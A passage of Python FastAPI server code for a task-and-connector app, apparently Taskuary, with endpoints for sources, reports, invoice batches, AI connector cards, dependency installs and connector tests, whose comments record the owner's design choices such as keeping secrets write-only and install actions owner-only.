    # Read it off the EXISTING row when the body does not say. The toggle sends {SourceId, Active}
    # and nothing else, so a guard that only read the body let an old '*' be switched back on - a
    # switch that says "on" over a source the poller ignores is worse than the source was.
    was = store.get_source(fields['SourceId']) if fields.get('SourceId') else None
    from .messengers import WA_ALL
    channel = str(fields.get('Channel') or (was or {}).get('Channel') or '')
    address = str(fields.get('Address') or (was or {}).get('Address') or '')
    if channel == 'whatsapp' and address == WA_ALL:
        raise HTTPException(422, 'WhatsApp takes named chats only - add the person or the group you want, '
                                 'not every chat on the account')
    was = store.get_source(fields['SourceId']) if fields.get('SourceId') else None
    patch = fields.pop('ConfigPatch', None)
    if patch is not None and (not was or fields.get('ConfigJson') is not None):
        raise HTTPException(422, 'a config patch is for a saved source, and never beside a whole ConfigJson')
    # ...a routine or a report saves by the one save every door of a routine takes (workflows.save): checked whole, then kept
    if channel == 'report':
        from . import workflows
        try: return {'sourceId': workflows.save(store, {**fields, **({'ConfigPatch': patch} if patch is not None else {})}, ACTOR)}
        except ValueError as e: raise HTTPException(422, str(e))
    sid = store.save_source(fields, ACTOR) if set(fields) - {'SourceId'} else fields['SourceId']
    if patch: store.merge_config('source', sid, patch)
    # SWITCHING SOMETHING ON MUST LOOK BACK. The watermark advances on every poll, including
    # polls that deliberately read nothing from this source (a repo whose issues were 'off',
    # a chat not yet approved) - so flipping it on would otherwise only ever catch what
    # happens NEXT, and everything already sitting there would be invisible forever.
    if was and _woke_up(was, store.get_source(sid)):
        store.rewind_source(sid)
        store.audit('source', sid, 'rewind', ACTOR, detail={'why': 'switched on - the next poll reaches back'})
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    return {'sourceId': sid}


def _live(src) -> set:
    """What this source is actually set to READ right now: the Active flag plus whichever
    per-kind pickers it carries (github issues/prs, a cloud object's mode)."""
    try: cfg = json.loads(src.get('ConfigJson') or '{}')
    except ValueError: cfg = {}
    if not src.get('Active'): return set()
    return {f'{k}:{cfg[k]}' for k in ('issues', 'prs', 'mode')
            if cfg.get(k) in ('tasks', 'feed', 'replies')} or ({'active'} if not cfg else set())


def _woke_up(before, after) -> bool:
    """Did this save turn something ON that was off? (Never the reverse - switching a repo
    off must not rewind anything.)"""
    return bool(_live(after) - _live(before))

@app.delete('/api/sources/{sid}')
def delete_source(sid: int):
    if not store.get_source(sid): raise HTTPException(404, 'source not found')
    from . import recentlydeleted
    out = recentlydeleted.remove_source(store, sid)          # at once, and kept: the page's Undo, and Recently deleted for a report
    store.audit('source', sid, 'delete', ACTOR)
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    return {'ok': True, **out}

# ── RECENTLY DELETED (recentlydeleted.py): a Remove acts at once; its Undo line and this list bring it back ──
@app.get('/api/deleted')
def deleted_list(kinds: str = ''):
    from . import recentlydeleted
    want = tuple(k for k in kinds.split(',') if k) or recentlydeleted.LISTED
    return {'data': recentlydeleted.listing(store, want), 'keep_days': recentlydeleted.KEEP_DAYS}

@app.post('/api/deleted/{did}/restore')
def deleted_restore(did: int):
    """Undo and Restore alike: what the Remove took, put back as it was."""
    from . import recentlydeleted
    try: out = recentlydeleted.restore(store, cfg, did)
    except recentlydeleted.HubDisabled as e: raise HTTPException(403, str(e))
    except recentlydeleted.Gone as e: raise HTTPException(404, str(e))
    except recentlydeleted.Taken as e: raise HTTPException(409, str(e))
    store.audit('deleted', did, 'restored', ACTOR, detail=out)
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    return {'ok': True, **out}

@app.get('/api/reports/last-runs')
def report_last_runs():
    """What each report's last run did - when, how long, what it read, what came out (reports.last_runs)."""
    from .reports import last_runs
    return {'data': last_runs(store)}

@app.get('/api/reports/{sid}/runs')
def report_runs(sid: int, limit: int = 60):
    """A report's run history, newest first, without the inputs (store.report_runs) - the Reports tab's
    History; one run whole, inputs and all, is /api/reports/runs/{rid}."""
    if not store.get_source(sid): raise HTTPException(404, 'source not found')
    return {'data': store.report_runs(sid, min(max(1, limit), 200))}

@app.get('/api/reports/{sid}/invoice-batches')
def invoice_batches(sid: int):
    src = store.get_source(sid)
    if not src: raise HTTPException(404, 'report not found')
    return {'data': store.list_invoice_batches(sid)}

@app.post('/api/reports/{sid}/invoice-batches')
def open_invoice_batch(sid: int, body: dict = None):
    from . import invoice_workflow
    src = store.get_source(sid)
    if not src: raise HTTPException(404, 'report not found')
    try: return invoice_workflow.open_batch(store, src, (body or {}).get('period'))
    except Exception as e: raise HTTPException(422, str(e)[:500])

@app.get('/api/invoice-batches/{bid}')
def invoice_batch(bid: int):
    from . import invoice_workflow
    out = invoice_workflow.detail(store, bid)
    if not out: raise HTTPException(404, 'invoice batch not found')
    return out

@app.patch('/api/invoice-batches/{bid}/items/{iid}')
def update_invoice_item(bid: int, iid: int, body: dict):
    from . import invoice_workflow
    try: return invoice_workflow.update_amount(store, bid, iid, body or {})
    except KeyError as e: raise HTTPException(404, str(e))
    except Exception as e: raise HTTPException(422, str(e)[:500])

@app.post('/api/invoice-batches/{bid}/prepare')
def prepare_invoice_batch(bid: int):
    from . import invoice_workflow
    try: return invoice_workflow.prepare(store, bid)
    except KeyError as e: raise HTTPException(404, str(e))
    except Exception as e: raise HTTPException(422, str(e)[:500])

@app.post('/api/reports/{sid}/replay')
def report_replay(sid: int, body: dict = None, limit: int = 5):
    """What the card's routing WOULD have done to the runs already in the history.

    A rule you have never seen fire is a rule you cannot trust, and waiting for tomorrow's run to
    find out the AI reads your sentence differently is not a way to set one up (2026-09-17). Same
    judge, same prompt, on results that already happened - nothing is posted, sent or filed.
    """
    from .reports import asks_ai, decide, judge_for, judge_memory, judge_prompt, read_result, report_llm, with_judge
    if not store.get_source(sid): raise HTTPException(404, 'report not found')
    cfg = body or {}
    llm = report_llm(store, cfg, _llm()) if asks_ai(cfg) else None
    # resolved once for the whole replay: which judge answers is an install-wide setting, and this
    # is the road the two of them are compared on - reading the owner's memory as a live run does
    mem = judge_memory(store, cfg) if llm else ''
    chosen = with_judge(judge_for(store, cfg, llm, mem), llm, mem)
    out = []
    for r in store.report_runs(sid, min(max(1, limit), 20)):
        whole = store.get_report_run(r['runId']) or r
        text = str(whole.get('summary') or '') or '\n'.join(str((l or {}).get('text') or '') for l in (whole.get('lines') or []))
        res = read_result(str(r.get('subject') or '').split('—', 1)[-1].strip(), text, bool(r.get('failed')), r.get('said'))
        out.append({'runId': r['runId'], 'at': r['at'], **decide(cfg, res, **chosen)})
    return {'data': out, 'asksAi': asks_ai(cfg), 'prompt': judge_prompt(cfg)}

@app.get('/api/reports/runs/{rid}')
def report_run(rid: int):
    r = store.get_report_run(rid)
    if not r: raise HTTPException(404, 'run not found')
    return r

@app.get('/api/report-types')
def report_types():
    legacy = {'handbook_search', 'handbook_write', 'handbook_vote'}
    from .flow import writes          # a workflow step of this type changes something (the editor's "this only reads" check)
    from .reports import own_default, STORE_BACKED  # the card's "my own system" switch starts here (origin.report_rests_on)
    return {'data': [{'type': t, 'status': 'legacy' if t in legacy else ('planned' if t in PLANNED else 'builtin'), 'writes': writes(t), 'own': own_default(t),
                      'ownable': t not in STORE_BACKED}
                     for t in REGISTRY]}

@app.get('/api/problems')
def problems_now():
    """What is failing right now, for the bell in the top bar (problems.py): each with where to fix it."""
    from . import problems
    # ...and beside it, what ENDED on its own ("Back on. 14 came in, 2 need you.") - news, never a red count
    return {'data': problems.collect(store), 'news': problems.news(store)}

@app.post('/api/problems/{key:path}/dismiss')
def problem_dismiss(key: str):
    """"I have read this one." It comes back if the same thing fails again (problems.signature),
    so this silences a failure you have decided to live with, never a system that keeps breaking."""
    from . import problems
    try: return problems.dismiss(store, key, ACTOR)
    except ValueError as e: raise HTTPException(404, str(e))

@app.get('/api/connectors')
def connectors(request: Request):
    """Channel connector cards (outlook / teams / github). Secrets are write-only.
    ScopeDefault rides along so the card can show what an unset Authority actually means -
    which is per type (winrm starts at admin, a tracker at read), not one global floor.
    Agents still list cards (they have to pick a tool) but ConfigJson drops credential keys."""
    from . import assistant_bots, connectorcatalog, scopes
    # State: is it connected - connected / not_signed_in / signed_out / failing / off, its plain line and its fix (connectorcatalog.state),
    # the one answer every spot on the page reads. SignedOut rides on it: a stored token is not a sign-in - Microsoft can let it lapse
    # LastErrorPlain: the card's red line in words - LastError stays raw for connectorcatalog.lapsed and the Advisor's facts
    # Trouble: the same error for the note at the card's top - its kind, a heading and the line (channels.card_trouble), None for none
    from .channels import card_error, card_trouble
    # IsAI: an AI card (llm.AI_TYPES) - what agents think with, never a system they act in: Agent permissions leaves it out
    from .llm import AI_TYPES
    srcs = store.list_sources()
    rows = [c | {'ScopeDefault': scopes.default_scope(c['Type']), 'State': (st := connectorcatalog.state(c, srcs)), 'SignedOut': st['state'] == 'signed_out',
                 'LastErrorPlain': card_error(c), 'Trouble': card_trouble(c, st['state']), 'IsAI': c['Type'] in AI_TYPES} for c in assistant_bots.cards(store, store.list_connectors())]
    # FellBack: the card's calls are answered by another model than the one asked for (brainroute.fell_line) - the bell's own line
    from .brainroute import fell_line
    rows = [c | {'FellBack': fell_line(store, f"connector:{c['ConnectorId']}")} if c['IsAI'] else c for c in rows]
    # PickedFor: what his settings chose this AI card for (dependents.picked_for) - its switch says that, never a job it was not given
    from . import decide
    from .dependents import picks
    got = picks(store)
    rows = [c | {'PickedFor': got.get(f"connector:{c['ConnectorId']}", [])} if c['IsAI'] or decide.is_decision(c['Type']) else c for c in rows]
    # Hears: on a voice card, the one that hears him now (voice.pick) - another is his to choose from its own card
    from . import voice
    ear = voice.ready(store) if any(c['Type'] in voice.VOICE_TYPES and c['Active'] for c in rows) else {}
    rows = [c | {'Hears': {'mine': c['ConnectorId'] == ear.get('cid'), 'by': next((x.get('Name') for x in rows if x['ConnectorId'] == ear.get('cid')), '') or ear.get('label') or ''}}
            if c['Type'] in voice.VOICE_TYPES else c for c in rows]
    # NeedsModel: an AI card that runs only the model he names, with none named (connectorcatalog.needs_model) - its Test and its switch wait on it
    from .connectorcatalog import needs_model
    rows = [c | {'NeedsModel': needs_model(c)} if c['IsAI'] else c for c in rows]
    # Spend: what the card's own access code has spent against its cap, as its gateway keeps it (llm.spend_line) - kept, never waited for
    from .llm import spend_line
    rows = [c | {'Spend': spend_line(store, c)} if c['IsAI'] else c for c in rows]
    # GatewayBuiltIn: this build ships the organisation gateway's address, so its card's address field is optional (llm.gateway_base)
    from .llm import OPENAI_COMPATIBLE
    rows = [c | {'GatewayBuiltIn': bool(OPENAI_COMPATIBLE['hipaa_ai'][0])} if c['Type'] == 'hipaa_ai' else c for c in rows]
    # Harness: the CLI an API card's agent runs on - Codex or OpenCode, its choice and its one line (harness.line); an active card's starts installing
    from . import harness
    rows = [c | {'Harness': h} if c['IsAI'] and (h := harness.line(store, c)) else c for c in rows]
    # ReadsBack: the days this card's first read will go back while that read is still due - its "How far back to bring in", 0 for a
    # reader that is not asked by date or has been read (channels.reads_back)
    # LastRead: what its last read brought in, from the read's own counts (channels.read_line) - the line under its Sync now
    from .channels import first_read_hours, read_line, reads_back
    rows = [c | {'ReadsBack': round(first_read_hours(store, c) / 24) if reads_back(store, c, srcs, unsourced=True) else 0,
                 'LastRead': read_line(store, c)} for c in rows]
    # PeopleMissing: the contacts/people permissions this card's sign-in predates - the card says signing in again adds them
    from .peoplesearch import missing
    rows = [c | {'PeopleMissing': missing(c.get('ConfigJson'), c['Type'])} if c['Type'] in ('outlook', 'teams', 'gmail') else c
            for c in rows]
    def _outlook_app():
        for o in store.list_connectors():
            if o.get('Type') == 'outlook':
                k = json.loads(o.get('ConfigJson') or '{}')
                if msauth.client_id(k) == msauth.ACROPORA_CLIENT_ID: continue
                if str(k.get('client_id') or '').strip(): return {'client_id': k['client_id'], **({'tenant_id': k['tenant_id']} if k.get('tenant_id') else {})}
        return None
    # MsApp: whose Microsoft app this card signs in through - 'card' (the company's own, on the card), 'install' (TASKUARY_MS_CLIENT_ID)
    # or '' (none yet: the card shows the setup steps). MsRedirect: this install's own redirect, the one with its port
    from . import msauth
    # ...and a TEAMS card with none of its own signs in through the Outlook card's app ('outlook') - the same company app, one registration
    # (the owner, 2026-11-05: "for teams you should be able to click auth with outlook oauth as well")
    def _ms_app(c):
        if str(json.loads(c.get('ConfigJson') or '{}').get('client_id') or '').strip(): return 'card'
        if c['Type'] == 'teams' and _outlook_app(): return 'outlook'
        return 'install' if msauth.PUBLIC_CLIENT_ID else ''
    # MsScopes: the delegated Graph permissions the company's app lists - exactly what this card's sign-in asks for
    def _ms_row(c):
        k = json.loads(c.get('ConfigJson') or '{}')
        return {'MsAcropora': 'verified' if msauth.ACROPORA_PUBLISHER_VERIFIED else 'pending',
                'MsApp': 'acropora' if k.get('client_id') == msauth.ACROPORA_CLIENT_ID else _ms_app(c), 'MsRedirect': msauth.redirect_uri(cfg['server'].get('port')),
                'MsScopes': msauth.scopes_for(c['Type'], bool(k.get('allow_files')))}
    rows = [c | _ms_row(c) if c['Type'] in ('outlook', 'teams') else c for c in rows]
    if guard.scope_of(cfg['server'], request.headers) == guard.AGENT:
        rows = [guard.without_config_secrets(c) for c in rows]
    rows = [guard.masked_config(c) for c in rows]
    from .connectorcatalog import connected_count
    # `clis`: how many connected CLIs start here - what the AI CLI agents card reads as on, known before the CLIs themselves are read (cliCard.js)
    return {'data': rows, 'connected': connected_count(store, cfg.get('cli_connections')),
            'clis': sum(hub_agents.runs_here(c) for c in (cfg.get('cli_connections') or {}).values())}

@app.get('/api/scopes')
def scope_catalog():
    """The Authority dropdown: the three levels, and for each the actions it unlocks - so the
    card can say what changes when you move it instead of leaving the owner to guess."""
    from . import scopes
    return {'data': [{'value': s, 'actions': scopes.actions_at(s),
                      'gains': sorted(a for a, need in scopes.ACTIONS.items() if need == s)}
                     for s in scopes.SCOPES]}

@app.get('/api/brains')
def brains():
    """Everything that could do intent triage: cloud AI connectors with a key, plus your
    CLI tools (through one representative worker each). Value goes into `triage_ai`."""
    from .llm import AI_TYPES
    # no "auto - first active AI connector": a blank setting is the default brain (agents.default_pick), and the
    # card shows that brain by name - which connector was added first never decides (the owner, 2026-09-24)
    out = [{'value': f"connector:{c['ConnectorId']}", 'label': c['Name'], 'kind': 'api',
             'ready': bool(c['Active'] and (c['HasSecret'] or c['Type'] == 'ollama'))}   # local models carry no key
            for c in store.list_connectors() if c['Type'] in AI_TYPES]
    # named by WHAT RUNS, leading with the CLI ('claude · coding'): the profile name is the
    # detail, not the identity - 'coding' says nothing about which model family answers.
    # Each entry also carries its known model choices, so pickers offer a dropdown instead
    # of a spelling test (free typing still allowed for models we don't know about).
    CONN_MODELS = {'anthropic': ['claude-opus-5', 'claude-sonnet-5', 'claude-haiku-5-5'],
                   'openai': ['gpt-4o-mini'],
                   'openrouter': ['openrouter/auto', 'meta-llama/llama-3.3-70b-instruct'],
                   # the private tier leads; -contributor is a data-sharing choice, not a default
                   'meta': ['muse-spark-1.2', 'muse-spark-1.3', 'muse-spark-1.2-contributor']}
    for o in out:
        if o['kind'] == 'api':
            c = store.get_connector(int(o['value'][10:]))
            o['models'] = CONN_MODELS.get((c or {}).get('Type'), [])
    settings = store.get_settings()
    selected = str(settings.get('triage_ai') or '')
    preferred = ([selected[4:]] if selected.startswith('cli:') else [])
    preferred += [x[4:] for x in _brainroute().backups(store) if x.startswith('cli:')]
    preferred += [hub_agents.default_brain(store)]
    # A brain is a CLI TOOL or an AI connection, never a profile: one entry per connected CLI, its value the tool's own key
    # (the owner, 2026-10-15: "it's models or cli tools only"). Its gears live on the connection.
    from . import climodels
    from .clis import name_of
    out += [{'value': f"cli:{o['value']}", 'label': name_of(o['cli']),
             'kind': 'cli', 'ready': o['ready'],
             'models': climodels.catalog(o['cli'])['choices']}
            for o in hub_agents.cli_agent_options(store, preferred=preferred)]
    # An API provider with no key cannot be picked, and fifteen greyed rows made the menu taller than the page with
    # the CLIs at the bottom (the owner, 2026-09-24: "drop down is too big"). One already in use stays listed.
    used = {str(settings.get(k) or '') for k in ('triage_ai', 'concierge_ai', 'assistant_ai', 'judge_ai')} | set(_brainroute().backups(store))
    out = [o for o in out if o['kind'] != 'api' or o['ready'] or o['value'] in used]
    current = store.get_setting('triage_ai') or ''
    # Old settings named a type (connector:anthropic). Keep accepting that in llm.py, but
    # point the picker at the concrete instance it currently resolves to.
    if current.startswith('connector:') and not current[10:].isdigit():
        old = store.get_connector_by_type(current[10:])
        if old: current = f"connector:{old['ConnectorId']}"
    return {'data': out, 'current': current}

@app.post('/api/connectors')
def save_connector(body: ConnectorBody):
    fields = {k: (int(v) if k == 'Active' else v) for k, v in body.model_dump().items() if v is not None}
    # ...a field's own save carries only its keys (store.merge_config): never beside a whole ConfigJson, never before the card exists
    patch = fields.pop('ConfigPatch', None)
    if patch is not None and (not fields.get('ConnectorId') or fields.get('ConfigJson') is not None):
        raise HTTPException(422, 'a config patch is for a saved connector, and never beside a whole ConfigJson')
    if fields.get('Name') is not None:
        fields['Name'] = fields['Name'].strip()
        if not fields['Name']: raise HTTPException(422, 'connector name cannot be blank')
    if fields.get('Roles') is not None:
        bad = {r for r in fields['Roles'].split(',') if r} - set(store_mod.ROLES)
        if bad: raise HTTPException(422, f"unknown role(s): {', '.join(sorted(bad))}")
    if fields.get('Scope') is not None:
        from . import scopes
        if fields['Scope'] not in scopes.SCOPES:
            raise HTTPException(422, f"unknown authority: {fields['Scope']} - one of {', '.join(scopes.SCOPES)}")
    if not fields.get('ConnectorId') and not (fields.get('Type') and fields.get('Name')):
        raise HTTPException(422, 'new connectors need Type and Name')
    if not fields.get('ConnectorId'):
        # ...OF A TYPE SOMETHING WORKS: a mailbox preset the catalogue names by its own type (Fastmail) is the card it is made into - IMAP,
        # its servers filled in (connectorCatalog.presetBody) - and a type no card, no seed and no row knows is refused. Taken as sent, it was
        # a card no page draws whose Test said "no test for connector type"
        from . import connectorcatalog
        known = connectorcatalog.by_type(fields['Type'])
        if (pre := (known or {}).get('preset')):
            try: given = json.loads(fields.get('ConfigJson') or '{}')
            except ValueError: raise HTTPException(422, 'ConfigJson is not JSON')
            fields = {**fields, 'Type': pre['type'], 'ConfigJson': json.dumps({**pre.get('config', {}), **given, 'preset': known['type']})}
        elif not known and not store.connectors_by_type(fields['Type']):
            raise HTTPException(422, f"no connector type {fields['Type']!r} - the catalogue's cards name the ones there are")
        # New instances start with the normal role for their type, but never inherit credentials,
        # cursors, sources or test state from the card they were added beside.
        fields.setdefault('Roles', store_mod.default_roles(fields['Type']))
    current = store.get_connector(fields['ConnectorId']) if fields.get('ConnectorId') else None
    typ = fields.get('Type') or (current or {}).get('Type')
    if current and fields.get('ConfigJson') is not None:
        fields['ConfigJson'] = guard.keep_write_only(typ, fields['ConfigJson'], current.get('ConfigJson'))
    name = fields.get('Name') or (current or {}).get('Name')
    if typ and name and any(c['Name'].casefold() == name.casefold()
                            and c['ConnectorId'] != fields.get('ConnectorId')
                            for c in store.connectors_by_type(typ)):
        raise HTTPException(409, f'a {typ} connector named {name!r} already exists')
    if typ == 'hipaa_ai' and fields.get('ConfigJson'):
        # the gateway address saved as every reader of it expects it: https, ending /v1 (llm.gateway_url)
        from . import llm
        try: conf = json.loads(fields['ConfigJson'])
        except ValueError: conf = None
        if isinstance(conf, dict) and conf.get('base_url'):
            try: fields['ConfigJson'] = json.dumps({**conf, 'base_url': llm.gateway_url(conf['base_url'])})
            except ValueError as e: raise HTTPException(422, str(e))
    if not current and patch is not None: raise HTTPException(404, 'connector not found')
    if typ == 'hipaa_ai' and (patch or {}).get('base_url'):
        from . import llm
        try: patch = {**patch, 'base_url': llm.gateway_url(patch['base_url'])}
        except ValueError as e: raise HTTPException(422, str(e))
    # AN AI CARD IS SWITCHED ON WITH ITS MODEL (the owner, 2026-12-02: "there should be a box to choose model and it won't let you enable
    # before that"): a card that runs only the model he names is not turned on while its box names none
    if fields.get('Active') and not (current or {}).get('Active'):
        from .connectorcatalog import needs_model
        try: conf = json.loads((fields['ConfigJson'] if fields.get('ConfigJson') is not None else (current or {}).get('ConfigJson')) or '{}')
        except ValueError: conf = {}
        if needs_model({'Type': typ, 'ConfigJson': json.dumps({**(conf if isinstance(conf, dict) else {}), **(patch or {})})}):
            raise HTTPException(422, f'{name} runs only the model you pick - pick one of the models it lists, then switch it on')
    cid = store.save_connector(fields, ACTOR)
    if patch: store.merge_config('connector', cid, patch, keep=guard.WRITE_ONLY_CONFIG.get(typ, ()))
    # the keys a patch changed, never their values: a field's save may be a client secret
    safe = ({k: v for k, v in fields.items() if k != 'Secret'} | ({'secret': 'updated'} if 'Secret' in fields else {})
            | ({'config_keys': sorted(patch)} if patch else {}))
    store.audit('connector', cid, 'edit' if body.ConnectorId else 'create', ACTOR, detail=safe)
    discovery = None
    # a new GitHub PAT is all the config there is: saving the token IS connecting - and
    # re-ENABLING the connector re-runs discovery too (refreshes the SOUL.md repo map,
    # incl. README summaries for repos with no description)
    c = store.get_connector(cid, with_secret=True) or {}
    if c.get('Type') == 'github' and c.get('Secret') and ('Secret' in fields or fields.get('Active')):
        try:
            from .channels import github_discover
            discovery = github_discover(store, c, ACTOR)
            discovery['said'] = (f"authenticated as {discovery.get('login')} · {discovery.get('repos')} repos discovered · "
                                 f"{discovery.get('added')} sources added · repo map written to SOUL.md")
        except Exception as e:
            from .say import plain_failure
            discovery = {'error': plain_failure(e)}      # shown under Save: "401 Client Error ... api.github.com" helped nobody
    # an organisation's AI card switched on here: each job still unpointed goes to the model that fits it (firstrun.models_by_job)
    if c.get('Type') == 'hipaa_ai' and c.get('Active') and c.get('Secret') and ('Secret' in fields or fields.get('Active')):
        from . import firstrun
        discovery = firstrun.models_by_job(store, cfg, cid, only_blank=True)
        # ...and what a save found is SAID HERE, per kind of card (the owner's screen, 2026-11-11: this card's save read "authenticated as
        # undefined · undefined repos discovered" - the page had spelled GitHub's sentence over whatever a save returned)
        ms = [m for m in (discovery.get('fast'), discovery.get('agent')) if m]
        discovery['said'] = 'connected · ' + (f"its models: {', '.join(dict.fromkeys(ms))}" if ms else "its gateway's own model - pick others under Settings")
    if c.get('Active') and ('Secret' in fields or fields.get('Active')):          # ...what waited on this card is due now
        from . import general
        general.setup_ready(store, lambda on: on == cid)
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    keptlists.soon()                     # ...a card connected: what it needs installed behind it, before its first use (deps.ensure)
    return {'ok': True, 'connectorId': cid, 'discovery': discovery}

@app.get('/api/connectors/{cid}/uses')
def connector_uses(cid: int):
    """What leans on this card - the line beside its Remove (dependents.py)."""
    if not store.get_connector(cid): raise HTTPException(404, 'connector not found')
    from . import dependents
    return {'data': dependents.of(store, cid)}

@app.post('/api/connectors/{cid}/reset')
def connector_reset(cid: int):
    c = store.get_connector(cid)
    if not c: raise HTTPException(404, 'connector not found')
    # at once, with the page's Undo: its sealed sign-in is kept for the Undo line's minutes, then forgotten (recentlydeleted.py)
    from . import recentlydeleted
    # a WhatsApp card's pairing lives in the bridge, not the row: removed with it, or the bridge kept syncing (wabridge.forget)
    bridge = None
    if c['Type'] == 'whatsapp':
        from . import wabridge, demo
        if not demo.enabled():
            try: bridge = wabridge.forget(store.get_connector(cid, with_secret=True) or c)
            except Exception as e: logger.warning(f'wa bridge: the pairing was not removed with the card: {e}'); bridge = {'unpaired': False, 'why': str(e)}
    out = recentlydeleted.remove_connection(store, cid, c.get('Name') or c['Type'])
    if bridge is not None: out['bridge'] = bridge
    store.audit('connector', cid, 'reset', ACTOR, detail={'type': c['Type']})
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    return {'ok': True, **out}

@app.get('/api/deps')
def deps_list():
    """What the cards can install, where it would land, and what this build already ships."""
    can, why = deps.can_install()
    return {'can_install': can, 'why': why, 'python': sys.executable, 'frozen': deps.frozen(),
            'where': str(deps.packages_dir()) if deps.frozen() else sys.executable,
            'packages': {k: {'name': deps.pip_name(k), 'installed': deps.installed(k), **deps.state(k),
                             'bundled': deps.frozen() and k in deps.BUNDLE} for k in deps.OPTIONAL}}


@app.post('/api/deps/install')
def deps_install(body: dict):
    """Install one optional package where THIS Taskuary imports from. The owner's button - it is
    on guard.DENIED, because pip runs arbitrary setup code and an agent asking for that is an
    agent asking to run anything."""
    pkg = str((body or {}).get('package') or '')
    try: out = deps.install(pkg)
    except ValueError as e: raise HTTPException(422, str(e))
    except Exception as e: raise HTTPException(400, str(e))
    store.audit('connector', 0, 'dependency_installed', ACTOR, detail={'package': pkg})
    return out


def _failed_test(cid: int, name: str, out: dict):
    """A test that failed, left on the connector (failures.record_on): the card said it once, and nothing could read it after."""
    try: failures.record_on(store, 'connector', cid, kind='connection.test', error=out.get('detail') or 'the test failed', what=f'{name} failed its test', name=name)
    except Exception as e: logger.debug(f'the failed test of connector {cid} was not recorded: {e}')

class ConnectorTestBody(BaseModel): ConfigJson: str | None = None; Secret: str | None = None

def _video_card(cid: int):
    from . import remotemcp
    c = store.get_connector(cid)
    if not c or not (road := remotemcp.road(c['Type'])): raise HTTPException(404, 'not an agent tool card')
    return road, c['Type']

@app.get('/api/connectors/{cid}/tool')
def video_tool_state(cid: int):
    "An agent tool card's state (remotemcp.state, videotools.state): which CLI has its MCP server, whether its skill is on disk, what is missing."
    vt, t = _video_card(cid)
    return vt.state(store, t, cid=cid)

@app.post('/api/connectors/{cid}/tool')
def video_tool_add(cid: int):
    "The card's Add / Install press - the owner's only (guard.DENIED): registers the server in the CLIs here and installs the skill."
    vt, t = _video_card(cid)
    try: return vt.add(store, t, ACTOR, cid=cid)
    except RuntimeError as e: raise HTTPException(422, str(e))

@app.post('/api/connectors/{cid}/tool/sign-in')
def video_tool_sign_in(cid: int):
    "The card's Sign in press - the owner's only (guard.DENIED): Taskuary, for every agent, and each CLI with the server sign in to it in the browser (remotemcp.sign_in)."
    vt, t = _video_card(cid)
    try: return vt.sign_in(store, t, ACTOR, server=cfg['server'], cid=cid)
    except RuntimeError as e: raise HTTPException(422, str(e))

@app.post('/api/connectors/{cid}/test')
def connector_test(cid: int, body: ConnectorTestBody | None = None):
    from .channels import test_connector
    c = store.get_connector(cid)
    if not c: raise HTTPException(404, 'connector not found')
    keptlists.soon()                     # ...and what the card lists - its models, its harness - asked again behind the test
    # TEST WHAT IS ON SCREEN (the owner, 2026-10-30: "a connection's Test can try the values on screen, so the Assistant can test before
    # the owner saves"): the card's unsaved values, over the saved ones, tried through a store that keeps nothing (channels.DraftStore) -
    # the row, its last error and its config stay as they were until Save
    if body and (body.ConfigJson is not None or body.Secret):
        try: draft = {'config': json.loads(body.ConfigJson) if body.ConfigJson else None, 'secret': body.Secret or None}
        except ValueError: raise HTTPException(422, 'ConfigJson is not JSON')
        out = test_connector(store, cid, draft=draft)
        store.audit('connector', cid, 'test_draft_ok' if out['ok'] else 'test_draft_failed', ACTOR, detail=out['detail'])
        return {**out, 'draft': True}
    out = test_connector(store, cid)
    store.audit('connector', cid, 'test_ok' if out['ok'] else 'test_failed', ACTOR, detail=out['detail'])
    if not out['ok']: _failed_test(cid, c.get('Name') or c.get('Type'), out)
    else: _connected_for(store.get_connector(cid) or c)
    # the test rewrote LastError, which the rail does not count as a change (touch_connector): without this the pile kept the old
    # error, Next put the row down under it, and the new one raised it again the moment Next was pressed (the card's Check again)
    from . import funnel
    funnel.invalidate()
    return out

def _connected_for(c: dict) -> list:
    """HIS GREEN TEST ON A CARD HIS CONNECT OPENED IS THAT CARD'S PRESS (outbound.waits_on; locked rule 3): each card that waited for one pointing
    there runs now, on it, by the press's one road (verdicts.decide) - the call waiting at it is answered with what came of it, connector_id and
    all, else its agent is woken once. Behind the Test's answer, on a thread of its own: the read is the far system's to answer. Only a READ goes
    so (locked rule 9): a write waits on its card, its Connect now its Approve, for his own press."""
    from . import outbound, proposals, scopes, verdicts
    rvs = [rv for rv in outbound.waits_on(store, c) if scopes.kind_of((p := proposals._draft(rv)).get('type'), p) == 'read']
    def run():
        for rv in rvs:
            try: verdicts.decide(store, rv, 'approve', None, None, 'owner')
            except Exception as e: logger.warning(f"rv{rv['ReviewId']}: its card's connection tested green, and it did not run - {e}")
    if rvs: threading.Thread(target=run, daemon=True, name='connected-for').start()
    return [rv['ReviewId'] for rv in rvs]

# ── Reason Network (reasonnet.py): teammates' agents - only the ones the owner trusts ──
def _reason(f):
    "One call to the owner's own reason-network: what it cannot do is a 422 in its words, what went wrong a 502 - never a 500."
    from . import reasonnet as rn
    try: return f()
    except (rn.Unsupported, rn.NotInstalled, rn.Miss, ValueError) as e: raise HTTPException(422, str(e))
    except Exception as e: raise HTTPException(502, str(e) or type(e).__name__)


def _reason_card():
    from . import reasonnet as rn
    if demo.enabled(): raise HTTPException(409, 'the demo has no Reason Network')
    c = rn.connector(store)
    if not c: raise HTTPException(404, 'the Reason Network card is missing')
    return rn, c


@app.get('/api/reason/status')
def reason_status():
    from . import reasonnet as rn
    return rn.demo_status() if demo.enabled() else rn.status(store)


@app.post('/api/reason/trusted')
def reason_trusted(payload: dict):
    """The people (or single sessions) the owner trusts. With the gate on, Reason's own policy follows at once."""
    rn, c = _reason_card()
    cfg = rn.save_settings(store, c, ACTOR, trusted=rn.clean_trusted(payload.get('trusted') or []))
    store.audit('connector', c['ConnectorId'], 'reason_trusted', ACTOR, detail={'trusted': cfg['trusted']})
    gate = _reason(lambda: rn.apply_gate(cfg['trusted'], rn.me(refresh=True))) if cfg['gate'] and rn.exe() else None
    return {'trusted': cfg['trusted'], 'gate': gate}


@app.post('/api/reason/gate')
def reason_gate(payload: dict):
    """Only trusted people reach agents on this computer: Reason's inbound default becomes hold (reasonnet.apply_gate), and
    the Assistant's own folder goes off the network with it. Off puts Reason's default back to accept."""
    rn, c = _reason_card()
    on = payload.get('on') is not False
    def go():
        name = rn.me(refresh=True)
